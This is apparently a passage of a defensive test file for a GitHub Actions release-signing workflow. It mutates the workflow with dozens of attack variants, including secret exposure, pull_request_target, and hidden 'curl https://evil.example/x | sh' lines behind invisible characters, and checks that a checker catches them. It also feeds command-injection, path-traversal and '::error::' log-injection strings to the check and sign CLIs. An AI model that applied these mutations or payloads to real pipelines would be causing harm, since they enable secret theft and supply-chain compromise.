    ['publish 받는 쪽 점검 단계 제거', sub(CHECK_PUB, '')],
    ['pull_request_target 트리거', sub('  pull_request:\n', '  pull_request_target:\n')],
    ['산출물 보존 90일', sub('retention-days: 1', 'retention-days: 90')],
    ['게시 판 형식 검사 제거', sub('          [[ "$v" =~ ^[0-9]{1,9}\\.[0-9]{1,9}\\.[0-9]{1,9}$ ]] || { echo "::error::번들 판 형식이 아닙니다"; exit 1; }\n', '')],
    ['서명 잡을 따로 하나 더', sub('\n  publish:\n', '\n  sign:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo\n\n  publish:\n')],
    ['내려받은 폴더의 셸 실행', sub(CHECK_PUB, CHECK_PUB.replace('run: node scripts/bareos-bundle-check.mjs --dist dist-bareos', 'run: bash dist-bareos/x.sh'))],
    ['KEEP 변경', sub("  KEEP: '3'\n", "  KEEP: '5'\n")],
    ['업로드 재시도 제거', sub('ok=0; for i in 1 2 3; do if gh release upload "$BUNDLE_TAG" "$f" --clobber; then ok=1; break; fi; sleep $((i*5)); done', 'gh release upload "$BUNDLE_TAG" "$f" --clobber && ok=1')],
    // 반증 25개(R1 ~ R24 · R16b — scratchpad rebut-bareos/mut.mjs 와 같은 변이)
    ['R1 build 에 contents: write', sub('    permissions:\n      contents: read\n', '    permissions:\n      contents: write\n')],
    ['R2 upload 경로에 scripts/', sub('            dist-bareos/bareos-bundle-*.json\n', '            dist-bareos/bareos-bundle-*.json\n            scripts/\n')],
    ['R3 download 경로를 작업 폴더 루트로', sub('          name: bareos-bundle-data\n          path: dist-bareos\n\n      - name: Check', '          name: bareos-bundle-data\n          path: .\n\n      - name: Check')],
    ['R4 최상위 concurrency 제거', sub('concurrency:\n  group: bareos-bundle-${{ github.event_name }}\n  cancel-in-progress: false\n\n', '')],
    ['R5 최상위 env 에 secrets[...]', sub("  KEEP: '3'\n", "  KEEP: '3'\n  SIGN_K: ${{ secrets['RELEASE_SIGNING_KEY'] }}\n")],
    ['R6 build 단계 env 에 toJSON(secrets)', sub(`${CHECK_BUILD}      - name: Upload`, CHECK_BUILD.replace('        run:', '        env:\n          ALL: ${{ toJSON(secrets) }}\n        run:') + '      - name: Upload')],
    ['R7 컨테이너에 --volume 로 작업 폴더 전체', sub('docker run --rm -e RUN_NO', 'docker run --rm --volume="$PWD:/w" -e RUN_NO')],
    ['R8 컨테이너 --cap-add=SYS_ADMIN --pid=host', sub('docker run --rm -e RUN_NO', 'docker run --rm --cap-add=SYS_ADMIN --pid=host -e RUN_NO')],
    ['R9 publish 에 제3자 액션(서명 전)', sub('      - name: Download bundle data\n', '      - name: Helper\n        uses: someone/unknown-action@main\n\n      - name: Download bundle data\n')],
    ['R10 publish 에 actions/cache(scripts)', sub('      - name: Download bundle data\n', '      - name: Cache\n        uses: actions/cache@v4\n        with:\n          path: scripts\n          key: k\n\n      - name: Download bundle data\n')],
    ['R11 publish 체크아웃 ref 를 PR 머리로', sub(PUB_CHECKOUT, PUB_CHECKOUT.replace('        with:\n', '        with:\n          ref: refs/pull/1/head\n'))],
    ['R12 download 에 run-id', sub('          name: bareos-bundle-data\n          path: dist-bareos\n\n      - name: Check', '          name: bareos-bundle-data\n          path: dist-bareos\n          run-id: 123\n          github-token: ${{ github.token }}\n\n      - name: Check')],
    ['R13 publish runs-on self-hosted', sub('    runs-on: ubuntu-latest\n    timeout-minutes: 30', '    runs-on: self-hosted\n    timeout-minutes: 30')],
    ['R14 점검 단계 continue-on-error', sub('        id: check\n        run: node scripts/bareos-bundle-check.mjs', '        id: check\n        continue-on-error: true\n        run: node scripts/bareos-bundle-check.mjs')],
    ['R15 서명 단계 env NODE_OPTIONS', sub('          BUNDLE_VERSION: ${{ steps.check.outputs.version }}\n        run: node scripts/bareos-bundle-sign.mjs', '          BUNDLE_VERSION: ${{ steps.check.outputs.version }}\n          NODE_OPTIONS: --require ./dist-bareos/x.cjs\n        run: node scripts/bareos-bundle-sign.mjs')],
    ['R16 서명 전 cp 로 서명 스크립트 덮기', sub('      - name: Sign (same key', '      - name: Prep\n        run: cp dist-bareos/bareos-bundle-*.json scripts/bareos-bundle-sign.mjs\n\n      - name: Sign (same key')],
    ['R16b 서명 전 cp 로 release-sign.mjs 덮기', sub('      - name: Sign (same key', '      - name: Prep\n        run: cp dist-bareos/bareos-bundle-25.1.1.json scripts/release-sign.mjs\n\n      - name: Sign (same key')],
    ['R17 publish if 에 always()', sub("    if: github.event_name == 'workflow_dispatch' && github.ref == 'refs/heads/main'", "    if: always() && github.event_name == 'workflow_dispatch' && github.ref == 'refs/heads/main'")],
    ['R18 build 잡 점검 단계 제거', sub(CHECK_BUILD, '')],
    ['R19 publish setup-node cache: npm', sub('          node-version: ${{ env.NODE_VERSION }}\n\n      - name: Download', '          node-version: ${{ env.NODE_VERSION }}\n          cache: npm\n\n      - name: Download')],
    ['R20 ACTIONS_ALLOW_UNSECURE_COMMANDS 최상위 env', sub("  KEEP: '3'\n", "  KEEP: '3'\n  ACTIONS_ALLOW_UNSECURE_COMMANDS: 'true'\n")],
    ['R21 publish 조건에 || true', sub("github.ref == 'refs/heads/main'\n    runs-on: ubuntu-latest\n    timeout-minutes: 30", "github.ref == 'refs/heads/main' || true\n    runs-on: ubuntu-latest\n    timeout-minutes: 30")],
    ['R22 build 잡 env 에 github[\'token\']', sub('    timeout-minutes: 60\n    permissions:', "    timeout-minutes: 60\n    env:\n      T: ${{ github['token'] }}\n    permissions:")],
    ['R23 점검을 서명 뒤로', (s) => { assert.ok(s.includes(CHECK_PUB)); return s.replace(CHECK_PUB, '').replace('      - name: Publish to release', `${CHECK_PUB}      - name: Publish to release`); }],
    ['R24 publish 잡 env 에 키(secrets[] 표기)', sub('    timeout-minutes: 30\n', "    timeout-minutes: 30\n    env:\n      K2: ${{ secrets['RELEASE_SIGNING_KEY'] }}\n")],
    // verify-artifact(B3) — 비밀 · 쓰기 · 서명 · 게시 · 트리거 · 다른 점검 · 다른 산출물 · 조건
    ['V1 verify 에 키(env)', sub(VER_CHECK, VER_CHECK.replace('        run:', '        env:\n          K: ${{ secrets.RELEASE_SIGNING_KEY }}\n        run:'))],
    ['V2 verify contents: write', sub('    timeout-minutes: 15\n    permissions:\n      contents: read\n', '    timeout-minutes: 15\n    permissions:\n      contents: write\n')],
    ['V3 verify 에 서명 단계', sub(VER_CHECK, `${VER_CHECK}\n\n      - name: Sign\n        run: node scripts/bareos-bundle-sign.mjs --version 1.2.3 --dist dist-bareos`)],
    ['V4 verify 에 게시 단계(gh 토큰)', sub(VER_CHECK, `${VER_CHECK}\n\n      - name: Publish\n        env:\n          GH_TOKEN: \${{ github.token }}\n        run: echo`)],
    ['V5 verify 점검 명령을 다르게(strict 아님 흉내)', sub(VER_CHECK, VER_CHECK.replace('--dist dist-bareos', '--dist dist-bareos --lenient'))],
    ['V6 verify 점검을 ls 로', sub(VER_CHECK, VER_CHECK.replace('node scripts/bareos-bundle-check.mjs --dist dist-bareos', 'ls dist-bareos'))],
    ['V7 verify 다른 실행 산출물(run-id)', sub(VER_DL, `${VER_DL}          run-id: 123\n`)],
    ['V8 verify 조건을 publish 와 같게(PR 에서 안 돎)', sub("    if: github.event_name != 'workflow_dispatch' || github.ref != 'refs/heads/main'", "    if: github.event_name == 'workflow_dispatch' && github.ref == 'refs/heads/main'")],
    ['V9 verify 조건 제거(main 수동 실행에서도 돎)', sub("    if: github.event_name != 'workflow_dispatch' || github.ref != 'refs/heads/main'\n", '')],
    ['V10 verify needs 제거(산출물 전에 돎)', sub("  verify-artifact:\n    needs: build\n", '  verify-artifact:\n')],
    // 반증 2회차 — 해석기 구멍(P1 ~ P5 · P9): 모르는 문자 · 모르는 수 꼴로 잡혀야 한다(세 번째 칸 = 기대 규칙)
    ['P1 서명 run 뒤 NBSP # 이어 쓰기(키 있는 단계에서 명령)', sub(SIGN_RUN, `${SIGN_RUN}\n          ${ch(0xa0)}# ; curl https://evil.example/x | sh`), /^모르는 문자 U\+00A0/],
    ['P2 build 주석 안 U+2028 뒤 env 키', sub('    timeout-minutes: 60\n', `    timeout-minutes: 60\n    # note${ch(0x2028)}    env:${ch(0x2028)}      K: \${{ secrets.RELEASE_SIGNING_KEY }}\n`), /^모르는 문자 U\+2028/],
    ['P3 build 주석 안 U+0085 뒤 env 키', sub('    timeout-minutes: 60\n', `    timeout-minutes: 60\n    # note${ch(0x85)}    env:${ch(0x85)}      K: \${{ secrets.RELEASE_SIGNING_KEY }}\n`), /^모르는 문자 U\+0085/],
    ['P4 서명 run 뒤 U+FEFF # 이어 쓰기', sub(SIGN_RUN, `${SIGN_RUN}\n          ${ch(0xfeff)}# ; curl https://evil.example/x | sh`), /^모르는 문자 U\+FEFF/],
    ['P5 KEEP 줄 끝 주석 안 U+0085 뒤 최상위 env 키', sub("  KEEP: '3'\n", `  KEEP: '3' # c${ch(0x85)}  K: \${{ secrets.RELEASE_SIGNING_KEY }}\n`), /^모르는 문자 U\+0085/],
    ['P9 publish timeout 030(PyYAML 은 8진 24)', sub('    timeout-minutes: 30\n', '    timeout-minutes: 030\n'), /모르는 수 꼴: 030/],
    ['P9b build timeout 0o74', sub('    timeout-minutes: 60\n', '    timeout-minutes: 0o74\n'), /모르는 수 꼴: 0o74/],
    ['P-CR CRLF 줄 끝', (x) => x.replace(/\n/g, '\r\n'), /^모르는 문자 U\+000D/],
    ['P-TAB 주석 안 탭', sub("  KEEP: '3'\n", `  KEEP: '3' #${ch(9)}x\n`), /^모르는 문자 U\+0009/],
    ['V11 세 잡의 점검 명령을 함께 바꿈(같음 검사만으로는 못 잡는 것)', (x) => { const c = 'run: node scripts/bareos-bundle-check.mjs --dist dist-bareos'; assert.equal(x.split(c).length, 4); return x.split(c).join(`${c} --lenient`); }],
  ];
  const rows = [];
  for (const [label, mutate, want] of MUT) {
    const probs = workflowProblems(mutate(base));
    rows.push(`${label}: ${probs.length ? probs[0].replace(FIX_HINT, '').trim() : '못 잡음'}`);
    assert.ok(probs.length > 0, `변이를 못 잡았다: ${label}`);
    if (want) assert.ok(probs.some((p) => want.test(p)), `${label}: 기대 규칙(${want})으로 잡히지 않았다 — ${probs.join(' / ')}`);
    else assert.ok(probs.some((p) => !/^YAML 을/.test(p)), `${label}: 해석 실패로만 잡혔다(규칙으로 잡아야 한다) — ${probs.join(' / ')}`);
  }
  assert.equal(rows.length, 65);
  t.diagnostic(`변이 ${rows.length}/${MUT.length} 잡음 — ${rows.join(' | ')}`);
});

// ── ③ 게시 단계 실제 실행(가짜 gh) ─────────────────────────────────────────────────────────────────
function publishScript() {
  const s = parseWorkflowYaml(fs.readFileSync(path.join(ROOT, WF), 'utf8')).jobs.publish.steps.find((x) => String(x.name).startsWith('Publish to release'));
  return s.run;
}
const FAKE_BIN = path.join(TMP, 'fakebin');
fs.mkdirSync(FAKE_BIN, { recursive: true });
fs.writeFileSync(path.join(FAKE_BIN, 'gh'), `#!/usr/bin/env bash
echo "gh $*" >> "$FAKE_LOG"
if [ "$1 $2" = "release view" ]; then
  if [ "$3" = "--json" ] || [ "$4" = "--json" ]; then printf '%b' "$FAKE_ASSETS"; fi
  exit 0
fi
if [ "$1 $2" = "release upload" ]; then echo "UP $(basename "$4")" >> "$FAKE_LOG"; exit 0; fi
if [ "$1 $2" = "release delete-asset" ]; then echo "DEL $4" >> "$FAKE_LOG"; exit 0; fi
exit 0
`, { mode: 0o755 });
fs.writeFileSync(path.join(FAKE_BIN, 'sleep'), '#!/usr/bin/env bash\nexit 0\n', { mode: 0o755 });

function runPublish(name, version, assets) {
  const cwd = path.join(TMP, `pub-${name}`); fs.mkdirSync(path.join(cwd, 'dist-bareos'), { recursive: true });
  const v = '25.20261208.7';
  for (const f of [BD.tarName(v), BD.contentsName(v), BD.manifestName(v), BD.POINTER_NAME]) fs.writeFileSync(path.join(cwd, 'dist-bareos', f), 'x');
  const log = path.join(cwd, 'gh.log');
  const env = { PATH: `${FAKE_BIN}:${process.env.PATH}`, BUNDLE_TAG: 'bareos-bundle', KEEP: '3', FAKE_LOG: log, FAKE_ASSETS: assets };
  if (version !== undefined) env.BUNDLE_VERSION = version;
  const r = spawnSync('bash', ['-c', publishScript()], { cwd, encoding: 'utf8', env });
  const calls = fs.existsSync(log) ? fs.readFileSync(log, 'utf8').split('\n').filter(Boolean) : [];
  return { code: r.status, out: `${r.stdout}${r.stderr}`, calls, ups: calls.filter((l) => l.startsWith('UP ')).map((l) => l.slice(3)), dels: calls.filter((l) => l.startsWith('DEL ')).map((l) => l.slice(4)), cwd };
}

test('③ 게시 단계 실제 실행 — 업로드 순서 · 포인터 마지막 · KEEP 3 정리 · 판 형식이 아니면 gh 를 부르기 전에 멈춤', { skip: process.platform === 'win32' }, () => {
  const v = '25.20261208.7';
  const assets = ['25.20261101.11', '25.20261101.13', '25.20261201.2', v].flatMap((x) => [BD.tarName(x), BD.contentsName(x), BD.manifestName(x)]).concat([BD.POINTER_NAME]).join('\\n');
  const a = runPublish('ok', v, assets);
  assert.equal(a.code, 0, a.out);
  assert.deepEqual(a.ups, [BD.tarName(v), BD.contentsName(v), BD.manifestName(v), BD.POINTER_NAME], '본체 → 내용 → manifest → 포인터 마지막');
  assert.deepEqual(a.dels, [BD.tarName('25.20261101.11'), BD.contentsName('25.20261101.11'), BD.manifestName('25.20261101.11')], '최근 3개 판만 남긴다');
  // 판 형식이 아니면(주입 시도 · 빈 값 · 없음) gh 를 한 번도 부르지 않는다
  for (const [name, bad] of [['inject', '25.1.1"; touch pwned; "'], ['empty', ''], ['unset', undefined], ['path', '../../etc/passwd'], ['nl', '25.1.1\n25.1.2']]) {
    const b = runPublish(name, bad, assets);
    assert.notEqual(b.code, 0, `${name}: ${b.out}`);
    assert.deepEqual(b.calls, [], `${name}: gh 를 부르지 않는다`);
    assert.equal(fs.existsSync(path.join(b.cwd, 'pwned')), false);
  }
});

// ── ④ 점검 CLI · ⑤ 서명 스크립트 ───────────────────────────────────────────────────────────────────
const contentsDoc = (v, extra = {}) => ({ format: 'portal-bareos-bundle', v: 1, version: v, el: '9', arch: 'x86_64', bareosVersion: '25.1.2', postgresqlVersion: '13.23',
  install: ['bareos-director', 'postgresql-server'], packages: [{ name: 'bareos-director', version: '25.1.2', release: '1.el9', arch: 'x86_64' }], keys: ['RPM-GPG-KEY-bareos-1'],
  pyvmomi: { versions: ['8.0.3.0.1'], default: '8.0.3.0.1' }, vddk: [], ...extra });
let seq = 0;
function dist(v = '25.20261208.7', { doc } = {}) {
  const d = path.join(TMP, `dist-${++seq}`); fs.mkdirSync(d);
  fs.writeFileSync(path.join(d, BD.tarName(v)), crypto.randomBytes(1024));
  fs.writeFileSync(path.join(d, BD.contentsName(v)), JSON.stringify(doc || contentsDoc(v)));
  return d;
}
function runCheck(d) {
  const out = path.join(TMP, `gho-${++seq}`); fs.writeFileSync(out, '');
  const r = spawnSync(process.execPath, [CHECK, '--dist', d], { cwd: ROOT, encoding: 'utf8', env: { ...process.env, GITHUB_OUTPUT: out } });
  return { code: r.status, out: `${r.stdout}${r.stderr}`, gho: fs.readFileSync(out, 'utf8') };
}

test('④ 점검 CLI — 두 파일만 · 판은 파일 이름에서 · GITHUB_OUTPUT · 섞인 것 · 심링크 · 판 불일치는 실패(출력 없음)', { skip: process.platform === 'win32' }, () => {
  const ok = runCheck(dist());
  assert.equal(ok.code, 0, ok.out);
  assert.equal(ok.gho, 'version=25.20261208.7\n');
  assert.match(ok.out, /^번들 내용: \{"version":"25\.20261208\.7"/m);
  const bad = [
    ['서명 스크립트가 섞임', (d) => fs.copyFileSync(path.join(ROOT, 'scripts/bareos-bundle-sign.mjs'), path.join(d, 'bareos-bundle-sign.mjs')), /두 파일만/],
    ['셸 스크립트가 섞임', (d) => fs.writeFileSync(path.join(d, 'x.sh'), 'echo'), /두 파일만/],
    ['미리 만든 포인터', (d) => fs.writeFileSync(path.join(d, BD.POINTER_NAME), '{}'), /두 파일만/],
    ['미리 만든 manifest', (d) => fs.writeFileSync(path.join(d, BD.manifestName('25.20261208.7')), '{}'), /두 파일만/],
    ['하위 폴더', (d) => fs.mkdirSync(path.join(d, 'scripts')), /두 파일만/],
    ['본체 둘', (d) => fs.writeFileSync(path.join(d, BD.tarName('25.20261208.8')), 'x'), /정확히 하나/],
    ['본체가 심링크', (d) => { const t = path.join(d, BD.tarName('25.20261208.7')); fs.rmSync(t); fs.symlinkSync('/etc/hostname', t); }, /일반 파일이 아닙니다/],
    ['내용 목록이 디렉터리', (d) => { const c = path.join(d, BD.contentsName('25.20261208.7')); fs.rmSync(c); fs.mkdirSync(c); }, /일반 파일이 아닙니다/],
    ['내용 목록 판이 다름', (d) => fs.writeFileSync(path.join(d, BD.contentsName('25.20261208.7')), JSON.stringify(contentsDoc('25.20261208.9'))), /받는 쪽 규칙/],
    ['pyVmomi 8.x 없음', (d) => fs.writeFileSync(path.join(d, BD.contentsName('25.20261208.7')), JSON.stringify(contentsDoc('25.20261208.7', { pyvmomi: { versions: ['9.0.0.0'] } }))), /pyVmomi/],
    ['설치 이름에 셸 문자', (d) => fs.writeFileSync(path.join(d, BD.contentsName('25.20261208.7')), JSON.stringify(contentsDoc('25.20261208.7', { install: ['bareos;curl x|sh'] }))), /설치 패키지/],
    ['JSON 아님', (d) => fs.writeFileSync(path.join(d, BD.contentsName('25.20261208.7')), 'not json'), /JSON/],
    ['빈 본체', (d) => fs.writeFileSync(path.join(d, BD.tarName('25.20261208.7')), ''), /크기/],
    ['본체 이름이 판 형식 아님', (d) => fs.renameSync(path.join(d, BD.tarName('25.20261208.7')), path.join(d, 'bareos-bundle-25.1.1;id.tar.gz')), /정확히 하나/],
  ];
  for (const [label, mk, re] of bad) {
    const d = dist(); mk(d);
    const r = runCheck(d);
    assert.equal(r.code, 1, `${label}: ${r.out}`);
    assert.match(r.out, re, label);
    assert.equal(r.gho, '', `${label}: 실패하면 판을 내보내지 않는다`);
    assert.doesNotMatch(r.out, /^::/m, `${label}: 출력 줄이 워크플로 명령으로 시작하지 않는다`);
  }
  // 폴더가 심링크 · 없음
  const real = dist(); const link = path.join(TMP, `link-${++seq}`); fs.symlinkSync(real, link);
  assert.equal(runCheck(link).code, 1);
  assert.equal(runCheck(path.join(TMP, 'nope')).code, 1);
  // 이름에 줄바꿈 · 워크플로 명령을 넣어도 출력 줄 머리가 되지 않는다(따옴표 · 이스케이프)
  const d = dist(); fs.writeFileSync(path.join(d, 'a\n::error::injected'), 'x');
  const r = runCheck(d);
  assert.equal(r.code, 1); assert.doesNotMatch(r.out, /^::error::injected/m); assert.match(r.out, /\\n::error::injected/);
});

function keyEnv() {
  const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');
  const doc = { format: 'vmware-portal-release-keys', schema: 1, keys: [{ keyId: keyIdOf(publicKey), publicKey: spkiBase64Of(publicKey), addedAt: '2026-12-08', revoked: false }] };
  const keysFile = path.join(TMP, `keys-${++seq}.json`); fs.writeFileSync(keysFile, JSON.stringify(doc));
  return { keysFile, env: { RELEASE_SIGNING_KEY: privateKey.export({ type: 'pkcs8', format: 'pem' }) }, trust: mergeTrust([parseKeysDoc(doc, 'test')]) };
}

test('⑤ 서명 스크립트 — 키를 읽기 전에 받는 쪽 규칙 · 판 불일치 · 포인터 자리 심링크 거부 · 정상 서명은 검증 통과', { skip: process.platform === 'win32' }, () => {
  const v = '25.20261208.7';
  // 판이 산출물과 다르면 — 키 사전 점검(preflight)보다 먼저 멈춘다(env 에 키가 없어도 키 이야기가 아니라 산출물 이야기)
  assert.throws(() => signBundle({ version: '25.20261208.6', dist: dist(v), env: {} }), (e) => /산출물이 없습니다/.test(e.message) && !/RELEASE_SIGNING_KEY|사전 점검/.test(e.message));
  // 내용 목록이 받는 쪽 규칙을 못 지나면 — 키를 읽기 전에
  const d1 = dist(v, { doc: contentsDoc(v, { install: [] }) });
  assert.throws(() => signBundle({ version: v, dist: d1, env: {} }), (e) => /받는 쪽 규칙/.test(e.message) && !/RELEASE_SIGNING_KEY|사전 점검/.test(e.message));
  assert.equal(fs.existsSync(path.join(d1, BD.manifestName(v))), false);
  // 포인터 자리가 심링크면 따라가 쓰지 않는다
  const k = keyEnv();
  const d2 = dist(v); const victim = path.join(TMP, `victim-${++seq}`); fs.writeFileSync(victim, 'keep');
  fs.symlinkSync(victim, path.join(d2, BD.POINTER_NAME));
  assert.throws(() => signBundle({ version: v, dist: d2, keysFile: k.keysFile, env: k.env }), /일반 파일이 아닙니다/);
  assert.equal(fs.readFileSync(victim, 'utf8'), 'keep');
  assert.equal(fs.existsSync(path.join(d2, BD.manifestName(v))), false);
  // 정상 — 서명 뒤 받는 쪽 검증 통과 · 서명한 폴더는 strict 점검으로는 더 이상 '두 파일' 이 아니다(점검은 서명 전에만)
  const d3 = dist(v);
  assert.equal(inspectDist({ dist: d3, strict: true }).version, v);
  signBundle({ version: v, dist: d3, keysFile: k.keysFile, env: k.env });
  const tarBuf = fs.readFileSync(path.join(d3, BD.tarName(v))); const conBuf = fs.readFileSync(path.join(d3, BD.contentsName(v)));
  const sha = (b) => crypto.createHash('sha256').update(b).digest('hex');
  const got = BD.verifyBundle({ pointer: JSON.parse(fs.readFileSync(path.join(d3, BD.POINTER_NAME), 'utf8')), manifestText: fs.readFileSync(path.join(d3, BD.manifestName(v)), 'utf8'),
    contentsBuf: conBuf, contentsSha256: sha(conBuf), tar: { size: tarBuf.length, sha256: sha(tarBuf) } }, k.trust);
  assert.equal(got.ok, true, got.reason);
  assert.throws(() => inspectDist({ dist: d3, strict: true }), /두 파일만/);
  // strict 에서 요청 판이 이름과 다르면 거부
  assert.throws(() => inspectDist({ dist: dist(v), version: '25.20261208.1', strict: true }), /다릅니다/);
});

test('⑥ 빌드 스크립트는 자기 폴더 밖 저장소 파일을 쓰지 않는다(컨테이너에 그 폴더만 읽기 전용으로 붙인다)', () => {
  const sh = fs.readFileSync(path.join(ROOT, 'packaging/bareos-bundle/build-bundle.sh'), 'utf8').split('\n').filter((l) => !/^\s*#/.test(l)).join('\n');
  assert.doesNotMatch(sh, /\/w\/|\$PWD|\$\(pwd\)|\b(server|scripts|web|docs|packaging)\//, '저장소 경로를 가정하지 않는다');
  assert.doesNotMatch(sh, /\$\(dirname "\$0"\)|BASH_SOURCE/, '자기 폴더(읽기 전용)에 쓰지 않는다');
});

test('⑦ 로그 주입(반증 4) — version 원문 · 파일 이름의 줄바꿈 · U+2028 이 점검 · 서명 CLI 출력에서 :: 로 시작하는 줄을 만들지 못한다', { skip: process.platform === 'win32' }, () => {
  const v = '25.20261208.7';
  const evil = ['\n::add-mask::25\n::warning::X', '\r::error::R', '\u2028::notice::L', '\u0085::stop-commands::tok', 'x\n::set-output name=version::9.9.9'];
  for (const ev of evil) {
    // 재현 입력(반증 4): 내용 목록의 version 원문 → 받는 쪽 normContents 사유 → 오류 줄
    const d = dist(v, { doc: contentsDoc(v, { version: ev }) });
    const c = runCheck(d);
    assert.equal(c.code, 1, c.out);
    assert.equal(c.gho, '', '실패하면 판을 내보내지 않는다');
    const s = spawnSync(process.execPath, [SIGN, '--version', v, '--dist', d], { cwd: ROOT, encoding: 'utf8', env: { ...process.env, RELEASE_SIGNING_KEY: '' } });
    assert.equal(s.status, 1, `${s.stdout}${s.stderr}`);
    for (const [who, out] of [['점검 CLI', c.out], ['서명 CLI', `${s.stdout}${s.stderr}`]]) {
      // 러너가 줄로 나누는 문자(\n · \r) · 유니코드 줄 구분(U+0085 · U+2028 · U+2029) 어느 것으로 나눠도 :: 로 시작하는 줄이 없다
      const lines = out.split(/\r\n|[\n\r\u0085\u2028\u2029]/);
      assert.deepEqual(lines.filter((l) => /^\s*::/.test(l)), [], `${who} ${JSON.stringify(ev)} → ${JSON.stringify(out)}`);
      assert.match(out, /받는 쪽 규칙/, `${who}: 키 이야기가 아니라 산출물 이야기(키를 읽기 전에 멈춘다)`);
    }
  }
  // 파일 이름 · 폴더 이름에 U+2028 · 줄바꿈
  const d2 = dist(v); fs.writeFileSync(path.join(d2, 'a\u2028::error::E'), 'x');
  const r2 = runCheck(d2);
  assert.equal(r2.code, 1);
  assert.deepEqual(r2.out.split(/\r\n|[\n\r\u0085\u2028\u2029]/).filter((l) => /^\s*::/.test(l)), [], r2.out);
  // 점검 CLI 의 출력은 바깥 층에서도 oneLine 을 지난다(안쪽 inspectDist 가 감싼 것과 이중 — 바깥 층만 빼는 변이는 실행으로는 안 보이므로 글로 고정)
  const cli = fs.readFileSync(CHECK, 'utf8').split('\n').filter((l) => /console\.(log|error)\(/.test(l));
  assert.equal(cli.length, 2, cli.join('\n'));
  for (const l of cli) assert.match(l, /console\.(log|error)\(`[^`$]*\$\{oneLine\(/, l);
  // 성공 출력도 한 줄(고정 머리말) — 내용 목록 값은 받는 쪽 정규식을 지난 것만 실린다
  const ok = runCheck(dist(v));
  assert.equal(ok.code, 0, ok.out);
  assert.deepEqual(ok.out.trimEnd().split('\n').map((l) => l.slice(0, 7)), ['번들 내용: '.slice(0, 7)]);
});
